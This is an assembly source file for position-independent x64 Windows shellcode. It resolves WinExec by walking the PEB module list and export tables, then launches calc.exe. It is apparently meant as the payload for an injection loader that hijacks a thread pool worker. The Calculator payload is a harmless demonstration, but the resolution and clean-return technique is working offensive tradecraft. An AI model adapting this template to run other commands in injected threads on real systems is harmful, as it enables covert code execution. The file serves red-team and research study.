# x64CalcShellcode - position-independent x64 shellcode that starts calc.exe and returns to its caller.
# Built for the WhisperLoader payload region (RX while it runs): it reads itself and writes only the stack.
#
#   as --64 -o calc.o CalcShellcode.asm && objcopy -O binary -j .text calc.o calc.bin
#
# 1. kernel32.dll through PEB->Ldr->InMemoryOrderModuleList (a module list walk, no hardcoded position)
# 2. WinExec through the export directory (the name is compared as one 8-byte load)
# 3. WinExec("calc.exe", SW_SHOW) on a 16-byte aligned stack with shadow space, then a clean return (RAX = 0):
#    the hijacked thread pool worker keeps running instead of being ended.
#
# Emulated against a synthetic PEB / loader list / export directory by tests/test_whispergen.py (CalcShellcode).

    .intel_syntax noprefix

    .section .text
    .global _start
_start:
    push    rbp
    mov     rbp, rsp
    and     rsp, -16                            # Win64 ABI alignment for the call below, whatever the entry stack was
    push    rbx
    push    rsi
    push    rdi
    push    r12
    push    r13
    push    r14
    sub     rsp, 0x20                           # shadow space

    mov     rax, qword ptr gs:[0x60]            # PEB
    mov     r14, [rax + 0x18]                   # PEB->Ldr
    add     r14, 0x20                           # &PEB_LDR_DATA.InMemoryOrderModuleList (list head)
    mov     r13, [r14]                          # first entry
    mov     rbx, 0x00636578456E6957             # "WinExec\0" as one little-endian qword

_next_module:
    cmp     r13, r14                            # back at the head: WinExec is nowhere
    je      _done
    mov     r12, [r13 + 0x20]                   # LDR_DATA_TABLE_ENTRY.DllBase (InMemoryOrderLinks-based)
    mov     r13, [r13]                          # Flink: next module
    cmp     word ptr [r12], 0x5A4D              # 'MZ'
    jne     _next_module
    mov     eax, dword ptr [r12 + 0x3C]         # IMAGE_DOS_HEADER.e_lfanew
    mov     r8d, dword ptr [r12 + rax + 0x88]   # PE32+: DataDirectory[0] (export table) RVA
    test    r8, r8
    jz      _next_module
    lea     r8, [r12 + r8]                      # IMAGE_EXPORT_DIRECTORY
    mov     r9d, dword ptr [r8 + 0x1C]          # AddressOfFunctions
    lea     r9, [r12 + r9]
    mov     esi, dword ptr [r8 + 0x20]          # AddressOfNames
    lea     rsi, [r12 + rsi]
    mov     edi, dword ptr [r8 + 0x24]          # AddressOfNameOrdinals
    lea     rdi, [r12 + rdi]
    mov     ecx, dword ptr [r8 + 0x18]          # NumberOfNames
                                                # (the table RVAs are 32-bit: a 64-bit load would swallow the next field)

_search:
    test    ecx, ecx
    jz      _next_module
    dec     ecx
    mov     eax, dword ptr [rsi + rcx * 4]      # export name RVA
    cmp     qword ptr [r12 + rax], rbx          # "WinExec" ?
    jne     _search

    movzx   eax, word ptr [rdi + rcx * 2]       # ordinal index
    mov     eax, dword ptr [r9 + rax * 4]       # WinExec RVA
    add     rax, r12                            # &WinExec
    lea     rcx, [rip + _cmd]
    mov     edx, 1                              # SW_SHOW
    call    rax

_done:
    add     rsp, 0x20
    pop     r14
    pop     r13
    pop     r12
    pop     rdi
    pop     rsi
    pop     rbx
    mov     rsp, rbp
    pop     rbp
    xor     eax, eax
    ret

_cmd:
    .asciz  "calc.exe"
